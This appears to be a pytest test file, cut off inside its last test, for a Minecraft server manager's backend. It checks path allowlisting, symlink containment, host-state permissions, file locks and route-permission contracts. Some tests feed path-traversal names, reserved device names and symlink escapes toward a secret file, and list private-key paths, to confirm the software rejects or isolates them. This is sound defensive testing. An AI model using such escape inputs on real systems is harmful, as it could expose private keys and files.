"""Allowlist v2.3 matrix, host-state layout, platform locks, contracts, and input-security."""

from __future__ import annotations

import contextlib
import importlib.machinery
import importlib.metadata
import importlib.util
import inspect
import json
import os
import re
import stat
import subprocess
import sys
import types
from pathlib import Path
from unittest.mock import MagicMock, patch

import pytest
import yaml
from fastapi import Depends, FastAPI

from app.api.deps import get_current_user, require_permission
from app.core import allowlist, version
from app.core.config import AppSettings
from app.core.exceptions import (
    GitHubAuthFailedError,
    GitHubNotConnectedError,
    GitHubPushRejectedError,
    InvalidValueError,
    NonFastForwardMainError,
    ValidationError,
    WebhookSignatureError,
)
from app.core.host_state import (
    HostStateContainmentError,
    HostStateError,
    HostStateLayout,
    HostStateSymlinkError,
    _ensure_directory,
    _ensure_marker,
    check_not_symlink_or_reparse,
    ensure_host_state_layout,
    is_lexically_absolute,
    normalize_host_root_path,
    resolve_host_state_layout,
    validate_server_segment,
)
from app.core.platform_lock import (
    FileLock,
    lock_file_nonblocking,
    set_cloexec_on_all_fds,
    unlock_file,
)
from app.core.version import get_app_version
from app.main import create_app
from app.modules.server.application.read_models import _read_raw_properties
from app.modules.server.domain.value_objects import JavaArguments, LaunchConfiguration
from app.modules.storage.encryption import load_or_create_backup_key
from tests.helpers import BACKEND_DIR

_REPO_ROOT = BACKEND_DIR.parent
_SCRIPTS_DIR = _REPO_ROOT / "scripts"
_SPEC_PATH = Path(__file__).resolve().parent / "fixtures" / "allowlist_matrix.tsv"
_HEALTH_GATE_DONE_REGEX = re.compile(
    r"^.*?\bINFO\b.*?: Done \([0-9.,]+s\)! For help, type [\"']help[\"']"
)


def _load_script_module(name: str, path: Path):
    loader = importlib.machinery.SourceFileLoader(name, str(path))
    spec = importlib.util.spec_from_loader(name, loader)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    loader.exec_module(module)
    return module


def _parse_matrix_block(source: Path) -> list[tuple[str, str]]:
    raw_lines = source.read_text(encoding="utf-8").split("\n")
    block = raw_lines[:-1] if raw_lines and raw_lines[-1] == "" else raw_lines
    if not block or block[0] != "path\texpected":
        raise ValueError(f"unexpected TSV header: {block[:1]!r}")
    rows: list[tuple[str, str]] = []
    for line in block[1:]:
        fields = line.split("\t")
        if len(fields) != 2:
            raise ValueError(f"malformed TSV row: {line!r}")
        decoded = fields[0].replace("\\n", "\n").replace("\\x00", "\x00")
        rows.append((decoded, fields[1]))
    return rows


MATRIX_ROWS = _parse_matrix_block(_SPEC_PATH)

V82_V85_REGRESSION_ROWS: tuple[tuple[str, str], ...] = (
    ("plugins/X/storage/cache.dat", "E"),
    ("version_history.json.bak", "E"),
    ("plugins/X/playerdata/abc.dat", "E"),
    ("mods/.connector/x.jar", "E"),
    ("versions/26.3/x.jar", "E"),
    ("world/players/steve.dat", "E"),
    ("config/mymod/cache/x.json", "E"),
    ("XaeroWaypoints/x.txt", "E"),
    ("logs/kubejs-server.log", "E"),
    ("crafttweaker.log", "E"),
    ("journeymap/x.json", "E"),
    ("local/x.txt", "E"),
    ("debug/x.json", "E"),
    ("config/x.toml.bak", "E"),
    ("forgottenrelics/defaultconfigs/x.toml", "E"),
    ("plugins/floodgate/key.pem", "C"),
    ("config/ssl/server.key", "C"),
    ("config/ssl/keystore.p12", "C"),
    ("plugins/Geyser-Skin/jks/client.jks", "C"),
    ("plugins/Essentials/config/key.pem", "C"),
    ("voicechat/voicechat-server.properties", "C"),
    ("voicechat/simple-voice-chat/voicechat-server.properties", "C"),
    ("shaderpacks/sub/Iris.jar", "A-CAS"),
    ("shaderpacks/sub/Iris.zip", "A-CAS"),
    ("resourcepacks/sub/deep/Pack.jar", "A-CAS"),
    ("resourcepacks/sub/deep/Pack.zip", "A-CAS"),
)

SECRET_AND_VOICECHAT_PATHS: tuple[str, ...] = (
    "plugins/floodgate/key.pem",
    "config/ssl/server.key",
    "config/ssl/keystore.p12",
    "plugins/Geyser-Skin/jks/client.jks",
    "plugins/Essentials/config/key.pem",
    "voicechat/voicechat-server.properties",
    "voicechat/simple-voice-chat/voicechat-server.properties",
)


# ── Allowlist v2.3 classification matrix & dir-fd containment ───────────────


class TestAllowlistV23Matrix:
    def test_tsv_matrix_110_rows_and_classification(self) -> None:
        assert len(MATRIX_ROWS) == 110
        mismatches = [
            (idx, path, expected, actual)
            for idx, (path, expected) in enumerate(MATRIX_ROWS)
            if (actual := allowlist.classify(path)) != expected
        ]
        assert not mismatches, "\n".join(
            f"row {idx}: {path!r} expected {expected!r}, got {actual!r}"
            for idx, path, expected, actual in mismatches
        )

    def test_reject_path_and_quarantine_invariants(self) -> None:
        for path, expected in MATRIX_ROWS:
            if expected == "REJECT-PATH":
                with pytest.raises(ValueError):
                    allowlist.validate_canonical_relpath(path)
            elif expected == "QUARANTINE":
                assert allowlist.HOSTILE_EXECUTABLE_QUARANTINE_REGEX.match(path) is not None

        for trailing in ("plugins/foo.", "dir./bar.yml", "plugins/foo ", "dir /bar.yml"):
            with pytest.raises(ValueError, match="trailing-dot/space segment"):
                allowlist.validate_canonical_relpath(trailing)

    @pytest.mark.parametrize(("path", "expected"), V82_V85_REGRESSION_ROWS)
    def test_v82_v85_regression_rows(self, path: str, expected: str) -> None:
        assert allowlist.classify(path) == expected

    def test_class_regex_and_health_gate_invariants(self) -> None:
        for path in (
            "plugins/X.jar",
            "mods/X.jar",
            "server.jar",
            "schematics/a.nbt",
            "shaderpacks/sub/Iris.jar",
            "resourcepacks/sub/deep/Pack.jar",
        ):
            assert allowlist.CLASS_E_DENYLIST_REGEX.match(path) is None, path

        for path in ("onx-jars.lock.json", "kubejs/probe/x.json", *SECRET_AND_VOICECHAT_PATHS):
            assert allowlist.CLASS_B_CONFIG_ALLOWLIST_REGEX.match(path) is None, path

        for path in SECRET_AND_VOICECHAT_PATHS:
            assert allowlist.CLASS_C_LIVE_STATE_REGEX.match(path) is not None, path
        assert allowlist.CLASS_C_LIVE_STATE_REGEX.match("ops.json.bak") is None
        assert allowlist.CLASS_A_JAR_REGEX.match("config/evil.jar") is None

        for done_line in (
            '[12:00:00 INFO]: Done (5.123s)! For help, type "help"',
            '[12:00:00] [Server thread/INFO]: Done (5s)! For help, type "help"',
            "[12:00:00] [ServerMain/INFO] [minecraft/DedicatedServer]: "
            'Done (5,5s)! For help, type "help"',
            "[12:00:00] [Server thread/INFO] [minecraft/DedicatedServer]: "
            'Done (5.0s)! For help, type "help"',
        ):
            assert _HEALTH_GATE_DONE_REGEX.match(done_line) is not None

        for non_boot in (
            "[Server thread/INFO]: <Player> Done (1.0s)!",
            '[12:00:00]: Done (5s)! For help, type "help"',
        ):
            assert _HEALTH_GATE_DONE_REGEX.match(non_boot) is None

    @pytest.mark.skipif(
        os.name != "posix" or not hasattr(os, "symlink"),
        reason="POSIX O_DIRECTORY dir-fd containment test",
    )
    def test_dir_fd_containment_and_symlink_escapes(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        root = tmp_path / "Server"
        nested = root / "sub"
        nested.mkdir(parents=True)
        (nested / "file.txt").write_text("ok", encoding="utf-8")

        outside_parent = tmp_path / "alt"
        outside = outside_parent / "server"  # casefold-equal basename
        outside.mkdir(parents=True)
        (outside / "secret.txt").write_text("secret", encoding="utf-8")

        fd = allowlist.open_safe_path_fd(root, "sub/file.txt")
        try:
            assert os.read(fd, 2) == b"ok"
        finally:
            os.close(fd)
        assert (
            Path(allowlist.resolve_safe_disk_path(root, "sub/file.txt"))
            == (nested / "file.txt").resolve()
        )

        # Intermediate & final symlinks + casefold-swapped escape blocked
        (root / "link").symlink_to(outside, target_is_directory=True)
        (root / "final-link").symlink_to(outside / "secret.txt")
        for target in ("link/secret.txt", "final-link"):
            with pytest.raises(allowlist.SymlinkEscapeError):
                allowlist.open_safe_path_fd(root, target)
        with pytest.raises(allowlist.SymlinkEscapeError):
            allowlist.resolve_safe_disk_path(root, "link/secret.txt")

        # Root itself is a symlink -> blocked
        root_link = tmp_path / "root-link"
        root_link.symlink_to(root, target_is_directory=True)
        with pytest.raises(allowlist.SymlinkEscapeError):
            allowlist.open_safe_path_fd(root_link, "sub/file.txt")
        with pytest.raises(allowlist.SymlinkEscapeError):
            allowlist.resolve_safe_disk_path(root_link, "sub/file.txt")

        # allow_create_parents works inside root, refuses through symlink
        fd_new = allowlist.open_safe_path_fd(
            root,
            "a/b/new.txt",
            flags=os.O_CREAT | os.O_WRONLY,
            mode=0o644,
            allow_create_parents=True,
        )
        os.close(fd_new)
        assert (root / "a" / "b" / "new.txt").is_file()
        with pytest.raises(allowlist.SymlinkEscapeError):
            allowlist.open_safe_path_fd(
                root,
                "link/x/new.txt",
                flags=os.O_CREAT | os.O_WRONLY,
                mode=0o644,
                allow_create_parents=True,
            )

        # Root inode identity change mid-traversal -> blocked
        real_stat = os.stat(root)
        raw = list(real_stat)
        raw[1] = real_stat.st_ino + 1
        altered_stat = os.stat_result(raw)

        class _OsProxy:
            def fstat(self, _fd: int) -> os.stat_result:
                return altered_stat

            def __getattr__(self, name: str) -> object:
                return getattr(os, name)

        monkeypatch.setattr(allowlist, "os", _OsProxy())
        with pytest.raises(allowlist.SymlinkEscapeError):
            allowlist.open_safe_path_fd(root, "sub/file.txt")
        with pytest.raises(allowlist.SymlinkEscapeError):
            allowlist.resolve_safe_disk_path(root, "sub/file.txt")


# ── Host-state layout, permissions, markers & Windows portability ───────────


class TestHostStateLayout:
    def test_panel_and_host_root_resolution_and_containment(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        servers_dir = tmp_path / "data" / "servers"
        servers_dir.mkdir(parents=True)

        # Explicit absolute panel root wins
        explicit = tmp_path / "custom" / "host-state"
        layout = resolve_host_state_layout(
            AppSettings(host_state_dir=str(explicit), servers_data_dir=str(servers_dir))
        )
        assert layout.root == Path(os.path.realpath(explicit))

        # Relative panel root resolves against CWD
        monkeypatch.chdir(tmp_path)
        rel_layout = ensure_host_state_layout(
            AppSettings(host_state_dir="rel-state", servers_data_dir=str(servers_dir))
        )
        assert rel_layout.root == tmp_path / "rel-state"

        # Fallback is sibling of servers_data_dir
        fb = resolve_host_state_layout(
            AppSettings(host_state_dir="", servers_data_dir=str(servers_dir))
        )
        assert fb.root == Path(os.path.realpath(tmp_path / "data" / "host-state"))

        # Containment violations rejected (equal, inside, enclosing, symlink alias)
        bad_roots: list[Path] = [
            servers_dir,
            servers_dir / "host-state",
            tmp_path / "data",
        ]
        if hasattr(os, "symlink"):
            alias = tmp_path / "srv_alias"
            try:
                alias.symlink_to(servers_dir)
                bad_roots.append(alias / "host-state")
            except OSError:
                pass
        for bad_root in bad_roots:
            with pytest.raises(HostStateContainmentError):
                resolve_host_state_layout(
                    AppSettings(host_state_dir=str(bad_root), servers_data_dir=str(servers_dir))
                )

        # Host root lexical normalization & relative rejection
        assert (
            resolve_host_state_layout(
                AppSettings(
                    host_state_host_dir="/opt/onx//state/../host-state",
                    servers_data_dir=str(servers_dir),
                )
            ).host_root
            == "/opt/onx/host-state"
        )
        assert (
            resolve_host_state_layout(
                AppSettings(
                    host_state_host_dir=r"D:\docker\data\host-state",
                    servers_data_dir=str(servers_dir),
                )
            ).host_root
            == "D:/docker/data/host-state"
        )
        assert (
            resolve_host_state_layout(
                AppSettings(
                    host_state_host_dir="",
                    host_data_dir="/opt/docker/servers",
                    servers_data_dir=str(servers_dir),
                )
            ).host_root
            == "/opt/docker/host-state"
        )
        assert (
            resolve_host_state_layout(
                AppSettings(
                    host_state_host_dir="",
                    host_data_dir="relative/servers",
                    servers_data_dir=str(servers_dir),
                )
            ).host_root
            is None
        )
        for rel in ("relative/path", "./host-state", "../state"):
            with pytest.raises(ValidationError):
                resolve_host_state_layout(
                    AppSettings(host_state_host_dir=rel, servers_data_dir=str(servers_dir))
                )

    def test_layout_permissions_symlink_and_file_rejection(self, tmp_path: Path) -> None:
        servers_dir = tmp_path / "servers"
        base = tmp_path / "base"
        base.mkdir()
        if os.name == "posix":
            os.chmod(base, 0o755)

        root = base / "p1" / "host-state"
        layout = ensure_host_state_layout(
            AppSettings(host_state_dir=str(root), servers_data_dir=str(servers_dir))
        )
        for d in (
            layout.root,
            layout.server_meta,
            layout.class_c_vault,
            layout.quarantine,
            layout.lec,
            layout.cas,
            layout.repos,
            layout.locks,
            layout.journal,
        ):
            assert d.is_dir()
            if os.name == "posix":
                assert stat.S_IMODE(d.lstat().st_mode) == 0o700

        if os.name == "posix":
            assert stat.S_IMODE(base.lstat().st_mode) == 0o755
            assert stat.S_IMODE((base / "p1").lstat().st_mode) == 0o700

            # Owned broader dir tightened; unowned broader dir fails
            broad = tmp_path / "broad"
            broad.mkdir()
            os.chmod(broad, 0o755)
            ensure_host_state_layout(
                AppSettings(host_state_dir=str(broad), servers_data_dir=str(servers_dir))
            )
            assert stat.S_IMODE(broad.lstat().st_mode) == 0o700

            os.chmod(broad, 0o755)
            with patch("os.geteuid", return_value=99999), pytest.raises(HostStateError):
                ensure_host_state_layout(
                    AppSettings(host_state_dir=str(broad), servers_data_dir=str(servers_dir))
                )

        # Symlinked root, symlinked subdir, and regular file root rejected
        real_dir = tmp_path / "real"
        real_dir.mkdir()
        if hasattr(os, "symlink"):
            sym_root = tmp_path / "sym"
            with contextlib.suppress(OSError):
                sym_root.symlink_to(real_dir)
                with pytest.raises(HostStateSymlinkError):
                    ensure_host_state_layout(
                        AppSettings(
                            host_state_dir=str(sym_root), servers_data_dir=str(servers_dir)
                        )
                    )

            sub_root = tmp_path / "sub_root"
            sub_root.mkdir()
            with contextlib.suppress(OSError):
                (sub_root / "server-meta").symlink_to(real_dir)
                with pytest.raises(HostStateSymlinkError):
                    ensure_host_state_layout(
                        AppSettings(
                            host_state_dir=str(sub_root), servers_data_dir=str(servers_dir)
                        )
                    )

        file_root = tmp_path / "file_root"
        file_root.write_text("x")
        with pytest.raises(HostStateError):
            ensure_host_state_layout(
                AppSettings(host_state_dir=str(file_root), servers_data_dir=str(servers_dir))
            )

    def test_server_segment_validation(self, tmp_path: Path) -> None:
        layout = HostStateLayout(
            root=tmp_path,
            server_meta=tmp_path / "server-meta",
            class_c_vault=tmp_path / "class-c-vault",
            quarantine=tmp_path / "quarantine",
            lec=tmp_path / "lec",
            cas=tmp_path / "cas",
            repos=tmp_path / "repos",
            locks=tmp_path / "locks",
            journal=tmp_path / "journal",
        )
        for valid in ("srv1", "srv-123", "server_abc", "A", "a" * 64):
            assert validate_server_segment(valid) == valid
            assert layout.server_meta_dir(valid) == layout.server_meta / valid

        for invalid in (
            "bad/../id",
            "../x",
            "",
            "CON",
            "nul",
            "com1",
            "lpt1",
            "-bad",
            "_bad",
            "a" * 65,
            "srv\0null",
            "srv/sub",
            "srv\\sub",
            ".",
            "..",
        ):
            with pytest.raises(InvalidValueError):
                validate_server_segment(invalid)
            with pytest.raises(InvalidValueError):
                layout.repo_dir(invalid)

    def test_marker_lifecycle_verification_and_fail_closed(self, tmp_path: Path) -> None:
        servers_dir = tmp_path / "servers"
        root = tmp_path / "state"
        settings = AppSettings(host_state_dir=str(root), servers_data_dir=str(servers_dir))
        l1 = ensure_host_state_layout(settings)
        l2 = ensure_host_state_layout(settings)
        assert len(l1.marker_id) == 32 and l2.marker_id == l1.marker_id

        marker = root / ".onx-host-state-id"
        if os.name == "posix":
            assert stat.S_IMODE(marker.lstat().st_mode) == 0o600
            os.chmod(marker, 0o644)
            ensure_host_state_layout(settings)
            assert stat.S_IMODE(marker.lstat().st_mode) == 0o600

        # Visible host path verified vs mismatched
        host_dir = tmp_path / "host_vis"
        host_dir.mkdir()
        verified = ensure_host_state_layout(
            AppSettings(
                host_state_dir=str(tmp_path / "s_ver"),
                host_state_host_dir=str(host_dir),
                servers_data_dir=str(servers_dir),
            )
        )
        assert verified.marker_status == "verified"

        bad_host = tmp_path / "host_bad"
        bad_host.mkdir()
        (bad_host / ".onx-host-state-id").write_text("0123456789abcdef0123456789abcdef\n")
        with pytest.raises(HostStateError, match="Host state marker mismatch"):
            ensure_host_state_layout(
                AppSettings(
                    host_state_dir=str(tmp_path / "s_mis"),
                    host_state_host_dir=str(bad_host),
                    servers_data_dir=str(servers_dir),
                )
            )

        # Invisible/Windows-spelled host root is unverified
        unver = ensure_host_state_layout(
            AppSettings(
                host_state_dir=str(tmp_path / "s_unv"),
                host_state_host_dir=r"C:\docker\host-state",
                servers_data_dir=str(servers_dir),
            )
        )
        assert unver.marker_status == "unverified"

        # Symlinked, corrupt, and binary garbage markers fail closed
        for name, setup in (
            (
                "sym",
                lambda d: (d / ".onx-host-state-id").symlink_to(tmp_path / "nonexistent"),
            ),
            ("corrupt", lambda d: (d / ".onx-host-state-id").write_text("not-a-uuid\n")),
            ("binary", lambda d: (d / ".onx-host-state-id").write_bytes(b"\xff\xfe")),
        ):
            d = tmp_path / f"bad_{name}"
            d.mkdir()
            try:
                setup(d)
            except OSError:
                continue
            with pytest.raises(HostStateError):
                ensure_host_state_layout(
                    AppSettings(host_state_dir=str(d), servers_data_dir=str(servers_dir))
                )

    def test_windows_portability_and_reparse_guard(self, tmp_path: Path) -> None:
        import app.core.host_state as mod

        source = inspect.getsource(mod)
        for token in (
            "import fcntl",
            "import pwd",
            "import grp",
            "import termios",
            "import resource",
            "dir_fd",
            "os.O_DIRECTORY",
            "os.O_NOFOLLOW",
        ):
            assert token not in source

        win_root = tmp_path / "win_state"
        with patch("os.name", "nt"):
            _ensure_directory(win_root)
            marker_id, status = _ensure_marker(win_root, None)
            assert len(marker_id) == 32 and status == "unverified"

        target = tmp_path / "reparse.txt"
        target.write_text("x")
        fake_stat = types.SimpleNamespace(st_file_attributes=0x400, st_mode=stat.S_IFREG | 0o644)
        with (
            patch("pathlib.Path.lstat", return_value=fake_stat),
            pytest.raises(HostStateSymlinkError, match="Reparse point"),
        ):
            check_not_symlink_or_reparse(target)

        assert is_lexically_absolute("/var/log") is True
        assert is_lexically_absolute(r"C:\Windows") is True
        assert is_lexically_absolute(r"\\server\share") is True
        assert is_lexically_absolute("relative/path") is False
        assert normalize_host_root_path(r"C:\docker\data\host-state") == "C:/docker/data/host-state"


# ── Platform lock ───────────────────────────────────────────────────────────


class TestPlatformLock:
    def test_cloexec_and_posix_windows_dispatch(self) -> None:
        with patch("os.name", "nt"), patch("os.listdir") as mock_listdir:
            set_cloexec_on_all_fds()
            mock_listdir.assert_not_called()

        mock_fcntl = MagicMock(LOCK_EX=1, LOCK_NB=2, LOCK_UN=8)
        mock_fcntl.fcntl.return_value = 0
        with (
            patch("os.name", "posix"),
            patch.dict("sys.modules", {"fcntl": mock_fcntl}),
            patch("os.listdir", return_value=["0", "1", "2", "3", "bad"]),
        ):
            set_cloexec_on_all_fds()
            assert mock_fcntl.fcntl.call_count >= 2

        with patch("sys.platform", "linux"), patch.dict("sys.modules", {"fcntl": mock_fcntl}):
            lock_file_nonblocking(10)
            mock_fcntl.flock.assert_called_with(10, 3)
            unlock_file(10)
            mock_fcntl.flock.assert_called_with(10, 8)
            mock_fcntl.flock.side_effect = OSError("EBADF")
            unlock_file(999)  # suppressed

        mock_msvcrt = MagicMock(LK_NBLCK=1, LK_UNLCK=2)
        with (
            patch("sys.platform", "win32"),
            patch.dict("sys.modules", {"msvcrt": mock_msvcrt}),
            patch("os.lseek") as mock_lseek,
        ):
            lock_file_nonblocking(10)
            mock_msvcrt.locking.assert_called_with(10, 1, 1)
            unlock_file(10)
            mock_msvcrt.locking.assert_called_with(10, 2, 1)
            assert mock_lseek.call_count == 2

    def test_file_lock_mutual_exclusion_context_and_timeout(self, tmp_path: Path) -> None:
        lock_file = tmp_path / "shared.lock"
        lock1, lock2 = FileLock(lock_file), FileLock(lock_file)
        assert lock1.acquire(timeout=0.5) is True
        assert lock2.acquire(timeout=0.05) is False
        lock1.release()
        assert lock1._fd is None

        with lock2 as acquired:
            assert acquired is True and lock2._fd is not None
        assert lock2._fd is None

        with patch("app.core.platform_lock.lock_file_nonblocking", side_effect=OSError("locked")):
            assert lock1.acquire(timeout=0.02) is False
            assert lock1._fd is None


# ── Route contract, YAML contracts, Ruff baseline, Version propagation ──────


@pytest.fixture(scope="module")
def route_checker():
    return _load_script_module("check_route_contract", _SCRIPTS_DIR / "check-route-contract")


@pytest.fixture(scope="module")
def live_routes(route_checker):
    return route_checker.collect_live(create_app())


class TestRouteAndRepoContracts:
    def test_route_checker_rules_and_parser(self, route_checker, tmp_path: Path) -> None:
        def fact(**kw):
            base = {"is_ws": False, "auth": True, "owner": False, "permissions": set()}
            base.update(kw)
            return base

        def contract(status: str, perm: str | set[str] | None):
            perms = {perm} if isinstance(perm, str) else (set(perm) if perm else None)
            return {"status": status, "permission": perms}

        # Exact match, uncovered, stale, method mismatch
        assert route_checker.check(
            [("GET", "/x", fact(permissions={"p"}))], {("GET", "/x"): contract("enforced", "p")}
        ) == (True, [])
        ok, probs = route_checker.check([("POST", "/x", fact(permissions={"p"}))], {})
        assert not ok and any("UNCOVERED" in p for p in probs)
        ok, probs = route_checker.check([], {("GET", "/x"): contract("enforced", "p")})
        assert not ok and any("STALE" in p for p in probs)

        # Permission mismatch, not-enforced, owner-only, public, missing, ws, unknown status
        ok, probs = route_checker.check(
            [("GET", "/s", fact())], {("GET", "/s"): contract("enforced", "settings:read")}
        )
        assert not ok and any("NOT-ENFORCED" in p for p in probs)

        ok, probs = route_checker.check(
            [("PATCH", "/s", fact(permissions={"settings:write"}))],
            {("PATCH", "/s"): contract("enforced", "settings:read")},
        )
        assert not ok and any("PERMISSION-MISMATCH" in p for p in probs)

        assert route_checker.check(
            [("PUT", "/o", fact(owner=True))], {("PUT", "/o"): contract("enforced", "owner")}
        )[0]
        assert not route_checker.check(
            [("PUT", "/o", fact(permissions={"x"}))], {("PUT", "/o"): contract("enforced", "owner")}
        )[0]

        assert route_checker.check(
            [("GET", "/h", fact(auth=False))],
            {("GET", "/h"): contract("not-applicable-public", None)},
        )[0]
        assert not route_checker.check(
            [("GET", "/h", fact(permissions={"x"}))],
            {("GET", "/h"): contract("not-applicable-public", None)},
        )[0]

        assert route_checker.check(
            [("GET", "/m", fact())], {("GET", "/m"): contract("missing", "server:read")}
        )[0]
        assert not route_checker.check(
            [("GET", "/m", fact(auth=False))], {("GET", "/m"): contract("missing", "server:read")}
        )[0]

        assert route_checker.check(
            [("WS", "/ws", fact(is_ws=True))], {("WS", "/ws"): contract("enforced-external", None)}
        )[0]
        assert not route_checker.check(
            [("WS", "/ws", fact(is_ws=True))], {("WS", "/ws"): contract("enforced", "user:read")}
        )[0]
        assert not route_checker.check(
            [("GET", "/ws", fact(auth=False))],
            {("GET", "/ws"): contract("enforced-external", None)},
        )[0]
        assert not route_checker.check(
            [("GET", "/h", fact(auth=False))], {("GET", "/h"): contract("bogus", None)}
        )[0]

        # parse_contract
        cfile = tmp_path / "c.yaml"
        cfile.write_text(
            "# comment\nroute_permissions:\n"
            '  "POST /api/v1/servers": {permission: "server:create", status: enforced}\n'
            '  "GET /health": {permission: null, status: not-applicable-public}\n'
            '  "GET /dl": {permission: '
            '"server.{id}.files OR server.{id}.view", status: enforced}\n',
            encoding="utf-8",
        )
        parsed = route_checker.parse_contract(cfile)
        assert parsed[("POST", "/api/v1/servers")] == {
            "status": "enforced",
            "permission": {"server:create"},
        }
        assert parsed[("GET", "/health")]["permission"] is None
        assert parsed[("GET", "/dl")]["permission"] == {"server.{id}.files", "server.{id}.view"}

    def test_committed_route_contract_and_main_exit_codes(
        self, route_checker, live_routes, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        contract = route_checker.parse_contract(_REPO_ROOT / "contracts" / "permissions.yaml")
        ok, problems = route_checker.check(live_routes, contract)
        assert ok is True, "\n".join(problems)
        assert len(live_routes) == len(contract)

        facts = {(m, p): f for m, p, f in live_routes}
        assert facts[("GET", "/api/v1/marketplace/search")]["permissions"] == {"plugin:manage"}
        assert facts[("POST", "/api/v1/servers/{server_id}/start")]["permissions"] == {
            "server.{id}.power"
        }
        assert facts[("PUT", "/api/v1/setup/access-mode")]["owner"] is True
        assert facts[("WS", "/ws")]["is_ws"] is True

        # Synthetic FastAPI app main() pass / drift exit codes
        synth = FastAPI()

        @synth.get("/health")
        def _h():
            return {"ok": True}

        @synth.get("/api/v1/me")
        def _me(_: None = Depends(get_current_user)):
            return {"ok": True}

        @synth.post("/api/v1/servers")
        def _cs(_: None = Depends(require_permission("server:create"))):
            return {"ok": True}

        monkeypatch.setattr(route_checker, "_boot_app", lambda _args: synth)
        ok_yaml = tmp_path / "ok.yaml"
        ok_yaml.write_text(
            '  "GET /health": {permission: null, status: not-applicable-public}\n'
            '  "GET /docs": {permission: null, status: not-applicable-public}\n'
            '  "GET /docs/oauth2-redirect": {permission: null, status: not-applicable-public}\n'
            '  "GET /openapi.json": {permission: null, status: not-applicable-public}\n'
            '  "GET /redoc": {permission: null, status: not-applicable-public}\n'
            '  "GET /api/v1/me": {permission: null, status: missing}\n'
            '  "POST /api/v1/servers": {permission: "server:create", status: enforced}\n',
            encoding="utf-8",
        )
        assert route_checker.main(["--contract", str(ok_yaml)]) == 0
        empty_yaml = tmp_path / "empty.yaml"
        empty_yaml.write_text("# empty\n", encoding="utf-8")
        assert route_checker.main(["--contract", str(empty_yaml)]) == 1

    def test_yaml_and_config_schema_contracts_integrity(self) -> None:
        class _UniqueKeyLoader(yaml.SafeLoader):
            pass

        def _construct_mapping(loader, node, deep=False):
            mapping = {}
            for k_node, v_node in node.value:
                k = loader.construct_object(k_node, deep=deep)
                if k in mapping:
                    raise ValueError(f"Duplicate key: {k}")
                mapping[k] = loader.construct_object(v_node, deep=deep)
            return mapping

        _UniqueKeyLoader.add_constructor(
            yaml.resolver.BaseResolver.DEFAULT_MAPPING_TAG, _construct_mapping
        )

        with open(_REPO_ROOT / "contracts" / "events.yaml", encoding="utf-8") as fh:
            events = yaml.load(fh, Loader=_UniqueKeyLoader)
        bc = events["events"]["backup.completed"]
        assert bc["version"] == 2
        assert {"size_human", "checksum_algorithm"} <= set(bc["payload"])

        with open(_REPO_ROOT / "contracts" / "plugin.yaml", encoding="utf-8") as fh:
            plugin = yaml.load(fh, Loader=_UniqueKeyLoader)
        assert plugin["lifecycle"]["states"].count("DISABLED") == 1
        assert {"ENABLING", "UNINSTALLING"} <= set(plugin["lifecycle"]["transitions"]["DISABLED"])

        with open(_REPO_ROOT / "contracts" / "config.schema.json", encoding="utf-8") as fh:
            schema = json.load(fh)
        provider_enum = schema["properties"]["provider_type"]["enum"]
        assert schema["properties"]["provider_type"]["default"] == "docker"
        assert "docker" in provider_enum
        assert "local" not in provider_enum and "local_windows" not in provider_enum
        assert {sub["type"] for sub in schema["properties"]["java_args"]["oneOf"]} >= {
            "array",
            "string",
        }

    def test_ruff_baseline_checker(self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
        checker = _load_script_module("check_ruff_baseline", _SCRIPTS_DIR / "check-ruff-baseline")
        assert checker.compare_counts({"E501": 10}, {"E501": 10}) == ([], [], [])
        assert checker.compare_counts({"E501": 10}, {"E501": 5}) == ([], [], ["E501"])
        assert checker.compare_counts({"I001": 1}, {}) == ([], ["I001"], ["I001"])
        assert checker.compare_counts({"I001": 1}, {"I001": 2, "X999": 1})[0] == ["I001", "X999"]

        baseline_file = tmp_path / "ruff-baseline.json"
        monkeypatch.setattr(checker, "_BASELINE_PATH", baseline_file)
        orig_current_counts = checker._current_counts
        for base, cur, expected_rc in (
            ({"I001": 1}, {}, 0),
            ({"E501": 10}, {"E501": 8}, 0),
            ({"I001": 1}, {"I001": 2}, 1),
            ({"I001": 1}, {"I001": 1, "X999": 1}, 1),
        ):
            baseline_file.write_text(json.dumps(base))
            monkeypatch.setattr(checker, "_current_counts", lambda c=cur: c)
            assert checker.main() == expected_rc

        # Execution failure exits 2; returncode 1 with empty JSON returns {}
        monkeypatch.setattr(checker, "_current_counts", orig_current_counts)
        fake_fail = type(
            "Fake",
            (),
            {
                "run": staticmethod(
                    lambda *_a, **_kw: types.SimpleNamespace(returncode=3, stdout="", stderr="err")
                )
            },
        )()
        monkeypatch.setattr(checker, "subprocess", fake_fail)
        with pytest.raises(SystemExit) as exc:
            checker._current_counts()
        assert exc.value.code == 2

        fake_ok_empty = type(
            "Fake",
            (),
            {
                "run": staticmethod(
                    lambda *_a, **_kw: types.SimpleNamespace(returncode=1, stdout="[]", stderr="")
                )
            },
        )()
        monkeypatch.setattr(checker, "subprocess", fake_ok_empty)
        assert checker._current_counts() == {}

    def test_version_single_source_and_propagation(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        version.get_app_version.cache_clear()
        try:
            assert version.get_app_version.cache_info().maxsize == 1
            assert version._pyproject_path().exists()
            assert get_app_version() == importlib.metadata.version("onx-manager") == "0.1.0"

            # No hardcoded "0.1.0" outside allowed fallback/floor files
            excluded = {
                "app/core/version.py",
                "app/modules/plugin/infrastructure/manifest.py",
            }
            offenders = [
                rel
                for p in (BACKEND_DIR / "app").rglob("*.py")
                if (rel := p.relative_to(BACKEND_DIR).as_posix()) not in excluded
                and re.search(r'"0\.1\.0"', p.read_text(encoding="utf-8")) is not None
            ]
            assert not offenders, f"Hardcoded version literal in: {offenders}"

            # Precedence: pyproject -> metadata -> emergency fallback
            monkeypatch.setattr(version, "_read_pyproject_version", lambda: "9.9.9")
            version.get_app_version.cache_clear()
            assert get_app_version() == "9.9.9"

            monkeypatch.setattr(version, "_read_pyproject_version", lambda: None)
            version.get_app_version.cache_clear()
            assert get_app_version() == importlib.metadata.version("onx-manager")

            def _not_found(name: str) -> str:
                raise importlib.metadata.PackageNotFoundError(name)

            monkeypatch.setattr(version.importlib.metadata, "version", _not_found)
            version.get_app_version.cache_clear()
